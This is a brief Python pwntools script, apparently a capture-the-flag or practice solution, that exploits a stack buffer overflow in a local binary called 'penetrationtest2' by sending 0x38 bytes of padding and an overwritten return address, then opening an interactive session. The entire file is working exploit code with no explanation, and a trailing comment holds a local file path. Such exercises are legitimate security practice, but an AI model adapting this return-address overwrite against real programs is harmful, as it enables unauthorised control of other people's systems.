from pwn import *

exe=ELF("./penetrationtest2")
p=process([exe.path])

payload=b'A'*0x38
payload+=p64(0x0000000000401166)
p.sendline(payload)
p.interactive()
#/mnt/c/Users/Admin/Documents/GitHub/shesellseashells